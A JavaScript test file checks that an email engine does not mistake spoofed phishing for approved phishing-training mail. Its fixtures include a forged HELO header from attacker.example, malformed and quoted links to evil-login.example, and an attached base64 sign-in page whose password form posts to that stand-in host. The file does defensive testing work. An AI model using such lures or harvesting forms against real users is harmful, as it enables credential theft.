'use strict';
// 0.6.104: phishing-training rules can't be borrowed. A HELO address literal isn't the delivering address; a link not
// written "https://", a quoted link, or an attachment (a QR code, a sign-in page) breaks a link-domain match. Every
// address, domain and email here is made up.
const test = require('node:test');
const assert = require('node:assert');
const E = require('../src/engine/spruce').load();
const sims = require('../src/simulations');
const { readMessage } = require('../src/engine/mime');

const USER = 'pat.fakewell@maple-schools.example';
const mail = ({ headers = [], body, extra = [] }) => Buffer.from([...headers, 'From: notice@parcel-alerts.example', `To: ${USER}`, 'Subject: Your package', 'Message-ID: <b1@parcel-alerts.example>',
    'MIME-Version: 1.0', ...extra, body].join('\r\n'));
const html = (body) => ['Content-Type: text/html; charset=utf-8', '', body];
const m = async (r, st) => sims.matchTraining(E, await readMessage(r), st);

test('an address literal the sender gave as its HELO is not the address Gmail received the email from', async () => {
    const byIp = { rules: [sims.ruleFrom({ name: 'Vendor', header: 'X-TestPhish', ips: '192.0.2.0/24' }).rule], domains: [] };
    const helo = 'Received: from [192.0.2.44] (host.attacker.example. [203.0.113.9]) by mx.google.com with ESMTPS id x1; Thu, 12 Nov 2026 10:00:00 -0800';
    assert.equal(await m(mail({ headers: [helo, 'X-TestPhish: 1'], extra: html('<p>hi</p>') }), byIp), null);
    const real = 'Received: from mail.vendor-relay.example (mail.vendor-relay.example. [192.0.2.44]) by mx.google.com with ESMTPS id x1; Thu, 12 Nov 2026 10:00:00 -0800';
    assert.equal((await m(mail({ headers: [real, 'X-TestPhish: 1'], extra: html('<p>hi</p>') }), byIp)).name, 'Vendor');
});

test('a link not written "https://", a quoted link, or an attachment breaks a match on the training link domains', async () => {
    const dom = { rules: [], domains: ['phish-vendor-training.example'] };
    const ok = '<a href="https://track.phish-vendor-training.example/p">Track it</a>';
    assert.equal((await m(mail({ extra: html(`<p>${ok}</p>`) }), dom)).by, 'links');
    assert.equal(await m(mail({ extra: html(`<p>${ok} <a href="https:evil-login.example/x">Sign in</a></p>`) }), dom), null, 'https: without slashes');
    assert.equal(await m(mail({ headers: ['In-Reply-To: <a@x.example>'], extra: html(`<p>${ok}</p><blockquote><a href="https://evil-login.example/x">Sign in</a></blockquote>`) }), dom), null, 'a quoted link');
    const page = Buffer.from('<html><body><form action="https://evil-login.example/post"><input type="password"></form></body></html>').toString('base64');
    const multipart = ['Content-Type: multipart/mixed; boundary="b1"', '', '--b1', 'Content-Type: text/html; charset=utf-8', '', `<p>${ok}</p>`,
        '--b1', 'Content-Type: text/html; name="Invoice.html"', 'Content-Disposition: attachment; filename="Invoice.html"', 'Content-Transfer-Encoding: base64', '', page, '--b1--'];
    assert.equal(await m(mail({ extra: multipart }), dom), null, 'an attached sign-in page');
});
